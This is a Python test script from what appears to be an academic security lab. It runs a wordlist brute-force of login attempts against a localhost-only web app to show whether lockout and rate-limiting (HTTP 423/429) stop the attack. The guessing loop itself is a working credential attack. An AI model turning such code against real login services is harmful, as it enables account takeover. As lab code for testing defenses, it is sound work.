"""
tests/localhost_bruteforce.py - Controlled Localhost Brute-Force Demonstration
================================================================================
ETHICAL & SAFETY GUARDRAIL:
This script validates that the target URL resolves strictly to localhost
(`127.0.0.1` or `localhost`) and refuses to execute against any external host.
It uses only the small 75-entry dummy wordlist (`tests/wordlist.txt`) against
the fictional lab account `alex.mercer`.

Usage:
  python tests/localhost_bruteforce.py --target http://127.0.0.1:5001/login
  python tests/localhost_bruteforce.py --target http://127.0.0.1:5002/login
"""

import argparse
import os
import sys
import time
from urllib.parse import urlparse

import requests

ALLOWED_LOCAL_HOSTS = {"127.0.0.1", "localhost", "::1"}


def validate_localhost_only(target_url: str) -> None:
    """Abort immediately if target_url is not a local loopback address."""
    parsed = urlparse(target_url)
    hostname = (parsed.hostname or "").lower()
    if parsed.scheme not in ("http", "https") or hostname not in ALLOWED_LOCAL_HOSTS:
        raise ValueError(
            f"[SECURITY ABORT] Refusing non-localhost target '{target_url}'. "
            "This academic lab tool only permits 127.0.0.1 or localhost."
        )


def run_bruteforce_demo(target_url: str, username: str, wordlist_path: str) -> dict:
    """Execute sequential login attempts from dummy wordlist against localhost app."""
    validate_localhost_only(target_url)

    if not os.path.exists(wordlist_path):
        raise FileNotFoundError(f"Wordlist not found: {wordlist_path}")

    with open(wordlist_path, "r", encoding="utf-8") as f:
        passwords = [line.strip() for line in f if line.strip()]

    print("=" * 70)
    print(f"  LOCALHOST BRUTE-FORCE LAB RUNNER")
    print(f"  Target URL : {target_url}")
    print(f"  Username   : {username}")
    print(f"  Wordlist   : {wordlist_path} ({len(passwords)} entries)")
    print("=" * 70)

    session = requests.Session()
    start_time = time.perf_counter()
    attempts = 0

    for idx, candidate in enumerate(passwords, start=1):
        attempts = idx
        resp = session.post(
            target_url,
            data={"username": username, "password": candidate},
            allow_redirects=True,
            timeout=5,
        )

        # Check for V2 HTTP 423 Locked or HTTP 429 Too Many Requests
        if resp.status_code in (423, 429) or "temporarily locked" in resp.text.lower() or "rate-limited" in resp.text.lower():
            elapsed = time.perf_counter() - start_time
            print(f"\n[BLOCKED] Attempt #{idx} ('{candidate}') -> HTTP {resp.status_code}")
            print(f"[+] Defense Triggered! Application throttled/locked the attack after {idx} attempts ({elapsed:.2f}s).")
            return {
                "status": "LOCKED_OR_THROTTLED",
                "attempts": idx,
                "found_password": None,
                "http_status": resp.status_code,
                "elapsed_seconds": round(elapsed, 3),
            }

        # Check if redirected to /dashboard (successful login in V1 or V2)
        if "/dashboard" in resp.url or "Authenticated User" in resp.text:
            elapsed = time.perf_counter() - start_time
            print(f"\n[CRACKED] Attempt #{idx}: Password FOUND -> '{candidate}'")
            print(f"[!] Compromised '{username}' in {idx} attempts ({elapsed:.2f}s).")
            return {
                "status": "PASSWORD_FOUND",
                "attempts": idx,
                "found_password": candidate,
                "http_status": resp.status_code,
                "elapsed_seconds": round(elapsed, 3),
            }

        if idx % 10 == 0 or idx == 1:
            print(f"  [Attempt {idx:02d}/{len(passwords)}] Tried '{candidate}' -> HTTP {resp.status_code} (Failed)")

    elapsed = time.perf_counter() - start_time
    print(f"\n[-] Completed {attempts} attempts in {elapsed:.2f}s. Password not found.")
    return {
        "status": "NOT_FOUND",
        "attempts": attempts,
        "found_password": None,
        "http_status": 200,
        "elapsed_seconds": round(elapsed, 3),
    }


if __name__ == "__main__":
    default_wordlist = os.path.join(os.path.dirname(__file__), "wordlist.txt")
    parser = argparse.ArgumentParser(description="Localhost-only Brute Force Lab Demo")
    parser.add_argument("--target", default="http://127.0.0.1:5001/login", help="Localhost login URL")
    parser.add_argument("--user", default="alex.mercer", help="Dummy target username")
    parser.add_argument("--wordlist", default=default_wordlist, help="Path to dummy wordlist")
    args = parser.parse_args()

    run_bruteforce_demo(args.target, args.user, args.wordlist)
